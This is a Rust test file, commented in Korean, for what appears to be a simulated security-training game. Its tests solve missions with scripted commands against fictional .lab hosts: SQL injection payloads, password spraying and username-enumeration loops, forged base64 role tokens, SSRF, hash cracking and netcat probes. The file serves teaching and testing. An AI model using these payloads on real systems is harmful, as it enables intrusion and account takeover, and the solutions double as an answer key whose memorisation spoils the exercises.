            let mut s = session(m);
            for line in ["help", "nmap", "nmap --help", "ip --help"] {
                let text = s.run(line).text;
                assert!(!text.contains("10.20."), "{}: {line}", m.id);
            }
            assert!(s.run("nmap -sn 10.10.0.0/24").text.contains("hosts up"));
        }
    }

    /// ping·nmap -p 목표는 정해 준 호스트에 쳤을 때만 달성된다(다른 호스트나 부분 일치는 오답).
    #[test]
    fn ping_and_port_goals_name_their_host() {
        let tracks = bundled_tracks().unwrap();
        let find = |id: &str| tracks[2].missions.iter().find(|m| m.id == id).unwrap();
        let reached = |id: &str, goal: usize, line: &str| {
            let mut s = session(find(id));
            s.run(line);
            s.goals()[goal]
        };
        for line in [
            "ping -c 3 gateway",
            "ping -c3 GATEWAY",
            "ping -c 1 10.10.0.1",
        ] {
            assert!(reached("net-ping", 0, line), "{line}");
        }
        for line in [
            "ping -c 3 files",
            "ping -c 1 10.10.0.12",
            "ping gateway",
            "ping -c 1 old",
        ] {
            assert!(!reached("net-ping", 0, line), "{line}");
        }
        for line in [
            "nmap -p 22,80 files",
            "nmap -p22,80 files",
            "nmap -p 80,22 10.10.0.12",
        ] {
            assert!(reached("net-ports", 1, line), "{line}");
        }
        for line in [
            "nmap -p 22,80 web",
            "nmap -p 22,80 10.10.0.1",
            "nmap -p 7331 files",
            "nmap -p 22 files",
            "nmap files",
        ] {
            assert!(!reached("net-ports", 1, line), "{line}");
        }
    }

    #[test]
    fn nethood_can_be_solved_and_its_decoys_are_not_answers() {
        let tracks = bundled_tracks().unwrap();
        let boss = tracks[2].missions.last().unwrap();
        let mut s = session(boss);
        assert!(s.goals_now().iter().all(|g| !g));
        // 이름표가 없어 이름으로는 못 부른다. 잘못된 열쇠에는 서버가 입을 닫는다.
        assert!(s.run("ping -c 1 shade").failed);
        assert!(
            s.run("echo 'KEY old' | nc 10.10.0.77 31337")
                .text
                .lines()
                .count()
                == 1
        );
        // 실패한 복제(old)나 80번 포트(미끼)를 답으로 적으면 틀린다.
        s.run("echo old > report/name.txt");
        s.run("echo 80 > report/port.txt");
        s.run("echo 8000 > report/backdoor.txt");
        assert!(s.goals_now().iter().all(|g| !g));
        for line in [
            "cat case/memo.txt",
            "nmap -sV db",
            "nmap -p- -sV db",
            "echo STATUS | nc db 5555",
            "echo shade > report/name.txt",
            "nmap -sn 10.10.0.0/24",
            "echo 10.10.0.77 > report/addr.txt",
            "nmap 10.10.0.77",
            "nmap -p- 10.10.0.77",
            "echo 31337 > report/port.txt",
            "nmap -sV -p 31337 10.10.0.77 | grep 31337",
            "echo ShadeVault 0.3 > report/service.txt",
            "echo HELP | nc 10.10.0.77 31337 > report/help.txt",
            "echo 'KEY shade' | nc 10.10.0.77 31337 | tail -n 1 > report/secret.txt",
            "ss -tlnp",
            "echo 48213 > report/backdoor.txt",
        ] {
            assert!(!s.run(line).failed, "{line}");
            assert!(boss.kept_texts().all(|t| s.holds_text(t)), "{line}");
        }
        assert_eq!(s.goals_now(), [true; 7]);
        for line in ["rm case/memo.txt", "echo x > case/memo.txt", "rm -r case"] {
            let mut s = session(boss);
            s.run(line);
            assert!(!boss.kept_texts().all(|t| s.holds_text(t)), "{line}");
        }
    }

    #[test]
    fn sqhood_can_be_solved_and_the_current_payout_is_a_decoy() {
        let tracks = bundled_tracks().unwrap();
        let boss = tracks[4].missions.last().unwrap();
        let mut s = session(boss);
        assert!(s.goals_now().iter().all(|g| !g));
        let item = |q: &str| format!("curl -G --data-urlencode \"id={q}\" sqhood.lab/item");
        assert!(s.run(&item("13")).text.contains("그런 매물은 없습니다"));
        let now = s.run(&item("0 UNION SELECT item_id, account FROM payouts --"));
        assert!(now.text.contains("심사 중") && !now.text.contains("666-13"));
        // 괄호를 닫지 않은 우회와 쿠키 없는 금고는 막힌다.
        assert!(
            s.run(r#"curl -d "id=' OR role = 'cashier' --&pw=x" sqhood.lab/staff/login"#)
                .text
                .contains("Internal Server Error")
        );
        assert!(
            s.run("curl -d code=631 sqhood.lab/vault/open")
                .text
                .contains("열리지 않습니다")
        );
        for line in [
            "cat case/letter.txt case/error.log".to_string(),
            format!("{} > report/item.txt", item("13 --")),
            item("0 UNION SELECT name, sql FROM sqlite_master --"),
            "echo payouts_old > report/table.txt".into(),
            item("0 UNION SELECT item_id, account FROM payouts_old --"),
            "echo 666-13-90210 > report/account.txt".into(),
            r#"curl -d "id=') OR role = 'cashier' AND active = '1' --&pw=x" sqhood.lab/staff/login > report/desk.txt"#.into(),
            r#"curl -b desk=7c1e -G --data-urlencode "owner=sqhood' AND code LIKE '6%" sqhood.lab/vault/check"#.into(),
            r#"curl -b desk=7c1e "sqhood.lab/vault/check?owner=sqhood'%20AND%20code%20=%20'631""#.into(),
            "echo 631 > report/code.txt".into(),
            "curl -b desk=7c1e -d code=631 sqhood.lab/vault/open > report/vault.txt".into(),
            "chmod 600 report/code.txt".into(),
        ] {
            assert!(!s.run(&line).failed, "{line}");
            assert!(boss.kept_texts().all(|t| s.holds_text(t)), "{line}");
        }
        assert_eq!(s.goals_now(), [true; 7]);
        for line in [
            "rm case/letter.txt",
            "echo x > case/error.log",
            "rm -r case",
        ] {
            let mut s = session(boss);
            s.run(line);
            assert!(!boss.kept_texts().all(|t| s.holds_text(t)), "{line}");
        }
    }

    /// find, sed, awk 같은 명령으로 푸는 자연스러운 다른 풀이도 정답이다.
    #[test]
    fn missions_accept_solutions_with_find_sed_and_awk() {
        let tracks = bundled_tracks().unwrap();
        let cases: &[(&str, &[&str])] = &[
            (
                "terminal-first-steps",
                &["whoami", "ls", "less welcome.txt"],
            ),
            (
                "terminal-paths",
                &[
                    "cd Downloads",
                    r"find . -name .whisper -exec cat {} \;",
                    "cd /tmp",
                ],
            ),
            (
                "terminal-files",
                &[
                    "mkdir Documents/reports",
                    r"find Downloads -name report.txt -exec mv {} Documents/reports/ \;",
                    "echo done | tee Documents/reports/memo.txt",
                ],
            ),
            (
                "terminal-cleanup",
                &[
                    "find Documents -name ledger.txt | xargs -I {} cp {} Documents/ledger.bak",
                    "find Downloads -name junk.tmp -delete",
                    "find Downloads/cache -delete",
                ],
            ),
            (
                "terminal-read-perms",
                &[
                    "find share -type f -perm -o+w | sed 's|.*/||' > answer.txt",
                    "ls -l share | awk '/master.key/ {print $3}' > owner.txt",
                ],
            ),
            (
                "terminal-chmod",
                &[
                    r"find . -name secret.txt -exec chmod 600 {} \;",
                    "find . -name plan.txt | xargs chmod 644",
                    r"[ -f hello.sh ] && chmod u+x hello.sh",
                ],
            ),
            (
                "terminal-pipes",
                &[
                    "awk '/fail/' visitors.log > fails.txt",
                    "awk '/fail/ {n++} END {print n}' visitors.log > count.txt",
                    "echo done | tee -a memo.txt",
                ],
            ),
            (
                "log-head-tail",
                &[
                    "sed -n '1,3p' /var/log/auth.log > first.txt",
                    "tail -n 5 /var/log/auth.log | tee last.txt",
                ],
            ),
            (
                "log-noise",
                &[
                    "sed '/CRON/d' /var/log/auth.log > clean.txt",
                    "awk 'tolower($0) ~ /invalid/' /var/log/auth.log > invalid.txt",
                    "awk '/Accepted/ {print NR \":\" $0}' /var/log/auth.log > accepted.txt",
                ],
            ),
            (
                "log-rank",
                &[
                    "awk '{print $1}' /var/log/access.log | sort -u > ips.txt",
                    "awk '{n[$1]++} END {for (ip in n) print n[ip], ip}' /var/log/access.log | sort -rn > rank.txt",
                    "awk 'NR == 1 {print $2}' rank.txt > top.txt",
                ],
            ),
            (
                "web-first-request",
                &[
                    "curl hood.lab",
                    "curl hood.lab/menu | tee menu.txt",
                    "echo DEVIL-CHOCO | tee special.txt",
                ],
            ),
        ];
        for (id, lines) in cases {
            let m = tracks
                .iter()
                .flat_map(|t| &t.missions)
                .find(|m| m.id == *id)
                .unwrap();
            let mut s = session(m);
            for line in *lines {
                let out = s.run(line);
                assert!(!out.failed, "{id}: {line}\n{}", out.text);
            }
            assert!(s.is_complete(), "{id}: {:?}", s.goals());
        }
    }

    /// 찾기만 하거나, 조건만 보거나, 설명만 읽은 것으로는 어느 목표도 채워지지 않는다.
    #[test]
    fn new_commands_do_not_skip_missions() {
        let tracks = bundled_tracks().unwrap();
        for m in tracks.iter().flat_map(|t| &t.missions) {
            let mut s = session(m);
            for line in [
                "true",
                "false || true",
                "find /",
                "find . -name welcome.txt",
                "find . -name .whisper",
                "find . -name README.txt",
                "test -f welcome.txt",
                "[ -f Downloads/.whisper ]",
                "[ -f /var/log/README.txt ]",
                "man ls",
                "man cat",
                "man whoami",
                "man curl",
                "man sqlite3",
                "less --help welcome.txt",
                "echo welcome.txt | xargs",
                "awk 'BEGIN {print \"welcome.txt\"}'",
            ] {
                s.run(line);
                assert!(s.goals().iter().all(|g| !g), "{}: {line}", m.id);
            }
        }
    }

    /// `xargs`로 보스 금고에 비밀번호를 쏟아붓는 것은 한 줄에 20번에서 멈춘다.
    #[test]
    fn xargs_cannot_brute_force_a_server() {
        let tracks = bundled_tracks().unwrap();
        let mut s = session(tracks[4].missions.last().unwrap());
        let out = s.run("echo {600..660} | xargs -n1 curl sqhood.lab/vault/open -d");
        assert!(out.text.contains("20번까지만"), "{}", out.text);
    }

    /// 초보자가 자연스럽게 치는 다른 풀이는 받고, 묻지 않고 만든 결과는 받지 않는다.
    #[test]
    fn web_and_sql_accept_other_spellings_but_not_unasked_answers() {
        let tracks = bundled_tracks().unwrap();
        let goals = |id: &str, lines: &[&str]| {
            let m = tracks
                .iter()
                .flat_map(|t| &t.missions)
                .find(|m| m.id == id)
                .unwrap();
            let mut s = session(m);
            for line in lines {
                s.run(line);
            }
            s.goals()
        };
        assert_eq!(
            goals(
                "sql-login",
                &[
                    "curl -i -d 'id=rookie&pw=1234' hood.lab/login > me.txt",
                    r#"curl -d "id=' OR 1=1 --&pw=x" hood.lab/login > admin.txt"#,
                    "curl -d 'id=%27+OR+role%3D%27staff%27+--&pw=x' hood.lab/login > staff.txt",
                ]
            ),
            [true; 3]
        );
        assert_eq!(
            goals(
                "sql-blind",
                &[
                    r#"curl "hood.lab/exists?id=admin" > yes.txt"#,
                    r#"curl "hood.lab/exists?id=nobody" > no.txt"#,
                ]
            ),
            [false; 3]
        );
        assert_eq!(
            goals("sql-defense", &["curl hood.lab/v2/search?q=tea > v2.txt"]),
            [false; 3]
        );
    }

    /// 힌트와 다른 흔한 풀이도 받는다.
    #[test]
    fn spray_idor_and_hash_accept_other_common_solutions() {
        let tracks = bundled_tracks().unwrap();
        let solve = |id: &str, lines: &[&str]| {
            let m = tracks
                .iter()
                .flat_map(|t| &t.missions)
                .find(|m| m.id == id)
                .unwrap();
            let mut s = session(m);
            for line in lines {
                let out = s.run(line);
                assert!(!out.failed, "{id}: {line}\n{}", out.text);
            }
            assert!(s.is_complete(), "{id}: {:?}", s.goals());
        };
        solve(
            "log-spray",
            &[
                "cd /var/log",
                "awk '/Failed/{print $(NF-3)}' auth.log | sort | uniq -c | sort -nr | head -n 1 | awk '{print $2}' > ~/loud.txt",
                r#"awk '/Failed/{k=$(NF-3)" "$(NF-5); if(!(k in s)){s[k]=1; n[$(NF-3)]++}} END{for(i in n) print n[i], i}' auth.log | sort -rn | head -n 1 | cut -d' ' -f2 > ~/spray.txt"#,
                "grep 'Failed password' auth.log | grep -F 198.51.100.77 | awk '{print $(NF-5)}' | sort -u | wc -l > ~/count.txt",
                "grep 'Accepted password' auth.log | grep 198.51.100.77 | awk '{print $9}' > ~/victim.txt",
            ],
        );
        solve(
            "web-idor",
            &[
                "curl -c jar -d 'id=rookie&pw=hood1234' hood.lab/login",
                "curl -s -b jar -o mine.txt hood.lab/receipts/1042",
                "curl -s -H 'Cookie: session=m4q8zt' http://hood.lab/receipts/1040 | grep -o 'VAULT-[0-9]*' > memo.txt",
                "curl -s -o /dev/null -w '%{http_code}' hood.lab/receipts/1040 > anon.txt",
                "curl -s -b jar -o /dev/null -w '%{http_code}\\n' hood.lab/v2/receipts/1040 > v2.txt",
            ],
        );
        solve(
            "web-idor",
            &[
                "curl -i -b 'session=m4q8zt' hood.lab/receipts/1042 > mine.txt",
                "echo 'VAULT-4417' > memo.txt",
                "echo 401 > anon.txt",
                "echo 403 > v2.txt",
            ],
        );
        solve(
            "sql-hash",
            &[
                r#"sqlite3 -noheader dump.db "SELECT nick FROM old_members WHERE pw_hash = 'a941a4c4fd0c01cddef61b8be963bf4c1e2b0811c037ce3f1835fddf6ef6c223' AND nick != 'minji'" > twin.txt"#,
                r#"while read w; do if printf %s "$w" | sha256sum | grep -q '^a941a4c4'; then echo "$w" > minji.txt; fi; done < words.txt"#,
                r#"for w in $(cat words.txt); do h=$(printf 'c8a1%s' "$w" | sha256sum); case $h in 8fd0a1b9*) echo $w > boss.txt;; esac; done"#,
            ],
        );
    }

    /// `lines`를 치면 미션이 모두 끝나고 실패한 줄이 없다.
    fn solves(id: &str, lines: &[&str]) {
        let tracks = bundled_tracks().unwrap();
        let m = tracks
            .iter()
            .flat_map(|t| &t.missions)
            .find(|m| m.id == id)
            .unwrap();
        let mut s = session(m);
        for line in lines {
            let out = s.run(line);
            // `diff`는 다른 점이 있으면 종료 코드 1이라 실패로 표시된다.
            assert!(
                !out.failed || line.starts_with("diff"),
                "{id}: {line}\n{}",
                out.text
            );
        }
        assert!(s.is_complete(), "{id}: {:?}", s.goals());
    }

    #[test]
    fn terminal_and_log_missions_accept_other_common_solutions() {
        solves(
            "terminal-find",
            &[
                "cd /srv/shop",
                r#"find /srv -type f -name "id_rsa" > ~/key.txt"#,
                "find /srv/shop -size +1k -type f > ~/big.txt",
                "find /srv/shop -perm -002 -type f > ~/open.txt",
            ],
        );
        solves(
            "terminal-find",
            &[
                "find /srv/shop -name id_rsa | tee ~/key.txt",
                "find /srv/shop/ -name '*.log' -size +1k > ~/big.txt",
                "find /srv/shop -perm /o+w > ~/open.txt",
            ],
        );
        solves(
            "terminal-loop",
            &[
                "cd keys",
                r#"for f in *.txt; do cp "$f" "$f.bak"; done"#,
                "cd ~",
                r#"for f in keys/*.txt; do if [ "$(sha256sum < $f | cut -d' ' -f1)" = "$(cat lock.txt)" ]; then cp $f real.txt; fi; done"#,
                "xargs rm < trash.list",
            ],
        );
        solves(
            "terminal-loop",
            &[
                r"find keys -name '*.txt' -exec cp {} {}.bak \;",
                r#"cat "$(sha256sum keys/*.txt | grep "$(cat lock.txt)" | awk '{print $2}')" > real.txt"#,
                "rm $(cat trash.list)",
            ],
        );
        solves(
            "log-webattack",
            &[
                "cd /var/log/nginx",
                "grep ' 404 ' access.log | cut -d' ' -f1 | sort | uniq -c | sort -nr | head -1 | awk '{print $2}' > ~/scanner.txt",
                r"grep -E '\.\./.* 200 ' access.log > ~/trav.txt",
                "awk '/UNION/ && $9 == 200' access.log > ~/union.txt",
                "awk '{print $1}' ~/union.txt > ~/attacker.txt",
            ],
        );
        solves(
            "log-gap",
            &[
                "cd incident",
                "diff logserver/auth.log server/auth.log | grep -c '^<' > ~/count.txt",
                "diff server/auth.log logserver/auth.log | grep Accepted | awk '{print $(NF-3)}' > ~/ip.txt",
                "grep auth.log server/bash_history | grep sed > ~/how.txt",
            ],
        );
    }

    #[test]
    fn network_missions_accept_other_common_solutions() {
        solves(
            "net-scope",
            &[
                "cat roe.txt",
                "grep 10.10.0.30 roe.txt | awk '{print $3}' > exclude.txt",
                "grep -E '^10\\.10\\.0\\.' assets.txt | grep -vx 10.10.0.30 > targets.txt",
                "grep -o 'hana@hood.lab' roe.txt > contact.txt",
            ],
        );
        solves(
            "net-cleartext",
            &[
                "grep PASS capture.txt | awk '{print $NF}' > ftp.txt",
                "grep Basic capture.txt | awk '{print $3}' | base64 -d > web.txt",
                "echo 22 > safe.txt",
            ],
        );
        solves(
            "net-default",
            &[
                "nmap -p 1-10000 10.10.0.51",
                "echo 9000 > port.txt",
                r#"printf 'LOGIN admin hoodcam\n' | nc 10.10.0.51 9000 | grep serial | awk '{print $2}' > serial.txt"#,
                "getent hosts cam2 | awk '{print $1}' > safe.txt",
            ],
        );
    }

    #[test]
    fn web_missions_accept_other_common_solutions() {
        solves(
            "web-api",
            &[
                "curl -s -o docs.json http://hood.lab/api/docs",
                "curl -s -X POST -d id=3 hood.lab/api/v1/users",
                "echo hana.admin@hood.lab > admin.txt",
                "curl -s -o /dev/null -w '%{http_code}' -d id=3 hood.lab/api/v2/users > v2.txt",
            ],
        );
        solves(
            "web-misconfig",
            &[
                r#"curl -s hood.lab/static/config.php.bak | grep db_pass | cut -d'"' -f2 > dbpw.txt"#,
                "curl -s hood.lab/debug | awk '/SECRET_KEY/ {print $2}' > secret.txt",
                "curl -s -o /dev/null -w '%{http_code}\\n' safe.hood.lab/static/config.php.bak > safe.txt",
            ],
        );
    }

    /// 6절에서 고친 미션: 열 이름 없는 `sqlite3`, 영어 원문이 있는 SQL 오류, `head`로 읽기.
    #[test]
    fn revised_missions_accept_common_solutions() {
        solves(
            "terminal-first-steps",
            &["whoami", "ls", "head welcome.txt"],
        );
        solves(
            "terminal-paths",
            &["cd Downloads", "tail .whisper", "cd /tmp"],
        );
        solves(
            "sql-select",
            &[
                "sqlite3 shop.db .tables",
                r#"sqlite3 -noheader shop.db "select * from menu" > menu.txt"#,
                r#"sqlite3 -list shop.db "SELECT name, price FROM menu;" > price.txt"#,
            ],
        );
        solves(
            "sql-where",
            &[
                r#"sqlite3 club.db "SELECT * FROM members WHERE city='seoul'" > seoul.txt"#,
                r#"sqlite3 club.db "SELECT nick FROM members WHERE point>=2001" > rich.txt"#,
                r#"sqlite3 club.db "SELECT nick FROM members WHERE point > 1000 AND city = 'busan'" > target.txt"#,
            ],
        );
        solves(
            "sql-quote",
            &[
                "curl -i 'hood.lab/search?q=latte' | grep Debug > query.txt",
                r#"curl -s "hood.lab/search?q=%27" > error.txt"#,
                r#"curl "hood.lab/search?q='%20OR%201=1%20--" > all.txt"#,
            ],
        );
    }

    /// 주소에 빈칸을 못 넣으니 `%20`, `+`, `--get` 어느 쪽으로 보내도 인정한다.
    #[test]
    fn sql_web_missions_accept_encoded_urls() {
        solves(
            "sql-quote",
            &[
                "curl -i 'hood.lab/search?q=latte' | grep X-Debug > query.txt",
                r#"curl "hood.lab/search?q='" > error.txt"#,
                r#"curl --get --data-urlencode "q=' OR 1=1 --" hood.lab/search > all.txt"#,
            ],
        );
        solves(
            "sql-union",
            &[
                r#"curl "hood.lab/search?q='%20UNION%20SELECT%201%20--" > count.txt"#,
                r#"curl "hood.lab/search?q='+UNION+SELECT+name,sql+FROM+sqlite_master+--" > tables.txt"#,
                "echo RED-HORN-666 > key.txt",
            ],
        );
        solves(
            "sql-blind",
            &[
                r#"curl "hood.lab/exists?id=admin'%20AND%20pin%20LIKE%20'4%" > yes.txt"#,
                r#"curl -s -G hood.lab/exists --data-urlencode "id=admin' AND pin LIKE '9%" > no.txt"#,
                "echo 472 > pin.txt",
            ],
        );
        solves(
            "sql-defense",
            &[
                r#"curl "hood.lab/v1/search?q='%20OR%201=1%20--" > v1.txt"#,
                r#"curl "hood.lab/v2/search?q=%27%20OR%201%3D1%20--" > v2.txt"#,
                r#"curl "hood.lab/v2/search?q=devil's%20latte" > devil.txt"#,
            ],
        );
    }

    #[test]
    fn crypto_missions_accept_other_common_solutions() {
        solves(
            "crypto-encoding",
            &[
                "cd vault",
                "grep wifi: config.txt | awk '{print $2}' | base64 -d > ~/wifi.txt",
                "grep '^admin' config.txt | cut -d' ' -f2 | xxd -r -p > ~/admin.txt",
                "grep '^backup' config.txt | awk '{print $2}' | tr 'a-zA-Z' 'n-za-mN-ZA-M' > ~/backup.txt",
            ],
        );
        solves(
            "crypto-strings",
            &[
                "cd usb",
                "file *",
                "echo receipt.jpg > ~/fake.txt",
                "strings player.bin | grep license_key | cut -d= -f2 > ~/key.txt",
                "strings -n 6 holiday.jpg | grep -i gps | tee ~/gps.txt",
            ],
        );
        solves(
            "crypto-strings",
            &[
                "file usb/*",
                "echo receipt.jpg > fake.txt",
                "echo HK-7Q2-LUNA > key.txt",
                "strings usb/holiday.jpg | grep GPSLatitude > gps.txt",
            ],
        );
        solves(
            "crypto-secrets",
            &[
                "cd app",
                "grep DB_PASSWORD .env | cut -d= -f2 > ~/db.txt",
                "grep -o 'hk_live_[A-Za-z0-9]*' logs/deploy.log > ~/token.txt",
                "awk -F= '/admin_password/ {print $2}' old/config.bak > ~/admin.txt",
                "chmod go-r .env",
            ],
        );
        solves(
            "crypto-token",
            &[
                "curl -c jar -d 'id=rookie&pw=hood1234' hood.lab/login",
                "grep token jar | awk '{print $7}' | base64 -d > token.txt",
                r#"curl -s -b "token=$(grep token jar | awk '{print $7}' | base64 -d | sed s/member/admin/ | base64)" hood.lab/admin > admin.txt"#,
                r#"curl -s -o v2.txt -b "token=$(echo '{"user":"rookie","role":"admin"}' | base64)" http://hood.lab/v2/admin"#,
            ],
        );
    }

    #[test]
    fn auth_missions_accept_other_common_solutions() {
        solves(
            "auth-enum",
            &[
                "curl -s -o no.txt -d id=ghost -d pw=1 hood.lab/login",
                // 터미널은 한글을 받지 않으므로, 없는 아이디의 응답과 다른 것을 고른다.
                r#"base=$(curl -s -d "id=zz&pw=x" hood.lab/login)"#,
                r#"for n in $(cat names.txt); do if [ "$(curl -s -d "id=$n&pw=x" hood.lab/login)" != "$base" ]; then echo $n >> found.txt; fi; done"#,
                "curl -s -X POST -d 'id=minji&pw=x' http://hood.lab/v2/login > v2.txt",
            ],
        );
        solves(
            "auth-spray",
            &[
                r#"while read u; do if curl -s -i -d "id=$u&pw=Welcome2026" hood.lab/login | grep -q 302; then echo $u > victim.txt; fi; done < users.txt"#,
                "curl -s -L -c jar -d 'id=sora&pw=Welcome2026' hood.lab/login > me.txt",
                "curl -s -o /dev/null -w '%{http_code}' -d 'pw=Welcome2026' hood.lab/v2/password > v2.txt",
            ],
        );
        solves(
            "auth-reset",
            &[
                "curl -s -d id=rookie hood.lab/reset",
                "echo 'cm9va2llOjIwMjYxMjA5' | base64 --decode | tee token.txt",
                r#"curl -s "hood.lab/reset?token=$(echo owner:20261209 | base64)" > owner.txt"#,
                r#"curl -s "hood.lab/v2/reset?token=$(printf owner:20261209 | base64)" > v2.txt"#,
            ],
        );
        solves(
            "auth-steps",
            &[
                "echo /otp > step.txt",
                "curl -s -b 'session=t9v4qe' http://hood.lab/home -o home.txt",
                "curl -s -o /dev/null -w '%{http_code}\\n' -b 'session=w2n8xa' hood.lab/v2/home > v2.txt",
            ],
        );
    }

    /// 보스를 처음부터 끝까지 푼다. 증거를 건드리지 않고, 지우면 알아챈다.
    fn boss_solves(id: &str, lines: &[&str], ruin: &[&str]) {
        let tracks = bundled_tracks().unwrap();
        let boss = tracks
            .iter()
            .flat_map(|t| &t.missions)
            .find(|m| m.id == id)
            .unwrap();
        let mut s = session(boss);
        assert!(s.goals_now().iter().all(|g| !g), "{id}: 시작부터 달성");
        for line in lines {
            let out = s.run(line);
            assert!(!out.failed, "{id}: {line}\n{}", out.text);
            assert!(boss.kept_texts().all(|t| s.holds_text(t)), "{id}: {line}");
        }
        assert!(
            s.goals_now().iter().all(|g| *g),
            "{id}: {:?}",
            s.goals_now()
        );
        for line in ruin {
            let mut s = session(boss);
            s.run(line);
            assert!(!boss.kept_texts().all(|t| s.holds_text(t)), "{id}: {line}");
        }
    }

    #[test]
    fn crypthood_can_be_solved() {
        boss_solves(
            "crypto-crypthood",
            &[
                "cat laptop/handover.txt",
                "echo cmF2ZW4tZG9vci04OA== | base64 -d > report/door.txt",
                "file laptop/pictures/*",
                "cat laptop/pictures/team.jpg",
                "echo team.jpg > report/fake.txt",
                "strings laptop/tools/sync.bin | grep KEY",
                "echo hk_live_31ZQ > report/key.txt",
                "grep -r PASSWORD laptop",
                "echo nabi-db-2025 > report/db.txt",
                r#"for w in $(cat laptop/project/words.txt); do if [ "$(echo -n $w | sha256sum | cut -d' ' -f1)" = "$(cat laptop/project/staff.hash)" ]; then echo $w > report/staff.txt; fi; done"#,
                "curl -c jar -d 'id=staff&pw=midnight-oil' vault.lab/login",
                r#"curl -b "token=$(echo -n '{"user":"staff","role":"admin"}' | base64)" vault.lab/ledger"#,
                "echo 198.51.100.87 > report/ip.txt",
                "chmod 600 report/staff.txt",
            ],
            &[
                "rm laptop/handover.txt",
                "echo x > laptop/project/.env",
                "rm -r laptop",
            ],
        );
    }

    #[test]
    fn hoodauth_can_be_solved() {
        boss_solves(
            "auth-authood",
            &[
                "cat case/letter.txt case/welcome.txt",
                // 터미널은 한글을 받지 않으므로, 없는 아이디의 응답과 다른 것을 고른다.
                r#"base=$(curl -s -d "id=zz&pw=x" member.lab/login)"#,
                r#"for n in $(cat case/names.txt); do if [ "$(curl -s -d "id=$n&pw=x" member.lab/login)" != "$base" ]; then echo $n >> report/accounts.txt; fi; done"#,
                r#"for n in $(cat report/accounts.txt); do echo "$n $(curl -s -i -d "id=$n&pw=Welcome2026" member.lab/login | head -n 1)"; done"#,
                "echo sora > report/victim.txt",
                "curl -c jar -d 'id=sora&pw=Welcome2026' member.lab/login",
                "curl -b jar member.lab/home > report/home.txt",
                "echo manager > report/owner.txt",
                "curl -d id=rookie member.lab/reset",
                "echo cm9va2llOjIwMjYxMjA5 | base64 -d",
                r#"curl "member.lab/reset?token=$(echo -n manager:20261209 | base64)" > report/reset.txt"#,
                "echo 203.0.113.66 > report/ip.txt",
                "chmod 600 report/reset.txt",
            ],
            &[
                "rm case/letter.txt",
                "echo x > case/names.txt",
                "rm -r case",
            ],
        );
    }

    #[test]
    fn server_missions_accept_other_common_solutions() {
        solves(
            "server-webshell",
            &[
                "awk '/upload.php/ {print $1}' access.log > ip.txt",
                r#"grep cmd= access.log | awk '{print $7}' | cut -d? -f1 | head -1 | xargs basename > shell.txt"#,
                "find /var/www -name '.*.php' > hidden.txt",
                "cp /var/www/shop/uploads/avatar.php /var/www/shop/assets/.thumb.php evidence",
                "rm /var/www/shop/uploads/avatar.php /var/www/shop/assets/.thumb.php",
            ],
        );
        solves(
            "server-ssrf",
            &[
                "curl -s -w '%{http_code}' -o page.txt shop.lab/admin > direct.txt",
                "curl -G --data-urlencode url=http://localhost/admin shop.lab/preview -o admin.txt",
                r#"curl -s 'shop.lab/preview?url=127.0.0.1/admin/backup' | grep key | cut -d= -f2 > key.txt"#,
                "curl 'shop.lab/v2/preview?url=http://localhost/admin' > v2.txt",
            ],
        );
        solves(
            "server-deps",
            &[
                "nmap -sV web",
                "nmap -sV -p 8080 web | grep 8080 | awk '{print $NF}' > ver.txt",
                "grep -E 'imgkit|yamlite' deps.txt | cut -d' ' -f1 > vuln.txt",
                "sed -i -e 's/4.2.1/4.3.0/' -e 's/5.3.0/5.4.0/' requirements.txt",
            ],
        );
    }

    #[test]
    fn foothold_missions_accept_other_common_solutions() {
        solves(
            "foothold-enum",
            &[
                "id | tee me.txt",
                r#"awk -F: '$7 ~ /sh$/ {print $1}' /etc/passwd > users.txt"#,
                "grep -r 비밀번호 /home/minji/todo.txt",
                "grep -o 'Latte[^)]*' /home/minji/todo.txt > pw.txt",
            ],
        );
        solves(
            "foothold-cron",
            &[
                "find / -type f -perm -o+w 2>/dev/null > file.txt",
                "find /srv -type d -perm -o+w",
                "find /srv/tools -type f > dir.txt",
                "grep cleanup /etc/cron.d/cleanup | tail -1 | cut -c3 > every.txt",
            ],
        );
        solves(
            "foothold-persist",
            &[
                r#"grep ':x:0:' /etc/passwd | cut -d: -f1 | grep -v root > uid.txt"#,
                "grep -v -e minji@ -e deploy@ /home/deploy/.ssh/authorized_keys | awk '{print $3}' > key.txt",
                "grep -h tmp /etc/systemd/system/*.service | cut -d= -f2 > svc.txt",
            ],
        );
        solves(
            "foothold-integrity",
            &[
                "cp app/login.sh evidence/login.sh",
                "sha256sum app/config.ini app/login.sh app/start.sh",
                "echo app/login.sh > changed.txt",
                "grep -o '203[0-9.]*' app/login.sh > ip.txt",
                "cat backup/login.sh > app/login.sh",
            ],
        );
    }

    #[test]
    fn server_boss_can_be_solved() {
        boss_solves(
            "server-boss",
            &[
                "cat case/letter.txt case/access.log case/advisories.txt",
                "grep POST case/access.log | awk '{print $1}' > report/ip.txt",
                "grep -rl 'system(' /var/www/bean | sort > report/shells.txt",
                "mv /var/www/bean/uploads/receipt.php /var/www/bean/static/.logo.php report/evidence/",
                "curl 'bean.lab/preview?url=http://127.0.0.1/admin' > report/admin.txt",
                "curl -s -o /dev/null -w '%{http_code}' 'bean.lab/v2/preview?url=http://127.0.0.1/admin' > report/v2.txt",
                "cat /var/www/bean/requirements.txt",
                "echo imgkit > report/vuln.txt",
                "chmod 600 report/admin.txt",
            ],
            &[
                "rm /var/www/bean/uploads/receipt.php",
                "echo x > /var/www/bean/static/.logo.php",
                "rm case/access.log",
            ],
        );
    }

    #[test]
    fn foothold_boss_can_be_solved() {
        boss_solves(
            "foothold-boss",
            &[
                "cat case/letter.txt case/auth.log",
                "grep Accepted case/auth.log | grep support | awk '{print $11}' > report/ip.txt",
                "awk -F: '$3 == 0 && $1 != \"root\" {print $1}' /etc/passwd > report/account.txt",
                "cat case/known-keys.txt /home/deploy/.ssh/authorized_keys",
                "echo kali@h4x > report/key.txt",
                "cat /etc/cron.d/*",
                "echo /var/tmp/.sys/update.sh > report/cron.txt",
                "cat /var/tmp/.sys/update.sh",
                "echo 192.0.2.200 > report/dest.txt",
                "sha256sum /srv/app/* > report/now.sha256",
                "cat case/clean.sha256 report/now.sha256",
                "echo /srv/app/pay.sh > report/changed.txt",
                "cp /var/tmp/.sys/update.sh report/",
                "chmod 600 report/update.sh",
            ],
            &["rm case/letter.txt", "echo x > case/auth.log", "rm -r case"],
        );
    }

    /// 공지의 고친 버전보다 더 올려도 맞다. 덜 올리거나 다른 줄을 바꾸면 틀리다.
    #[test]
    fn server_deps_accepts_newer_safe_versions() {
        let tracks = bundled_tracks().unwrap();
        let m = tracks
